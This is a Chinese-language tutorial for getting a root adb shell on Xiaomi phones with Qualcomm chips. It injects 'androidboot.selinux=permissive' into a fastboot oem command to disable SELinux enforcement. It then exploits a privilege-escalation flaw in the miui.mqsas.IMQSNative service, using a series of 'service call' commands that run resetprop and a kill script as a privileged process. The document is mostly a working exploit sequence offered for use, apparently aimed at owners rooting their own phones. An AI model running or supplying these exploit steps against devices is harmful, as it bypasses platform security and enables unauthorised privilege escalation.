# ADBD 方案 - 可获得adb shell的无提权文件root
最近爆出小米的服务提权漏洞，大家肯定希望获得更高权限来做更多事情，现在，开始第一步教程，我们将开启adbd的root shell，以便获得完整终端和su selinux上下文



仅限高通机型！！！



===== FBI Warning =====

请注意：该漏洞与方法并不适用于所有高通设备，如您在实践中遇到任何未预期的问题，请立即停止

===== FBI Warning =====



第一步：fastboot修改selinux 为宽容

将手机重启至fastboot，然后执行以下命令并等待



fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive



fastboot continue



开机后打开开发者模式，启用usb调试。



第二步：修改prop，强制使用root启动adbd



提前下载好resetprop，打开终端输入以下命令推送到手机

adb push resetprop /data/local/tmp

adb shell chmod +x /data/local/tmp/resetprop

并添加adbd重启脚本k.sh

adb shell "printf 'kill -9 `pgrep adbd`' > /data/local/tmp/k.sh; chmod 777 /data/local/tmp/k.sh"

接着输入 adb shell 进入 shell

输入以下命令触发漏洞

service call miui.mqsas.IMQSNative 21 i32 1 s16 "/data/local/tmp/resetprop" i32 1 s16 "ro.debuggable 1" s16 "/dev/null" i32 60



service call miui.mqsas.IMQSNative 21 i32 1 s16 "/data/local/tmp/resetprop" i32 1 s16 "ro.secure 0" s16 "/dev/null" i32 60



service call miui.mqsas.IMQSNative 21 i32 1 s16 "/data/local/tmp/resetprop" i32 1 s16 "service.adb.root 1" s16 "/dev/null" i32 60



service call miui.mqsas.IMQSNative 21 i32 1 s16 "/system/bin/sh" i32 1 s16 "/data/local/tmp/k.sh" s16 "/dev/null" i32 60



此时会自动退出shell，输入adb root验证，如果显示”adbd is already running as root“，那么恭喜你，此时输入 adb shell，然后输入id，你就会看到你的selinux上下文变成了u:r:su:s0

如果显示其他内容，那么就说明本漏洞不支持你的设备，或者是你输错了命令。
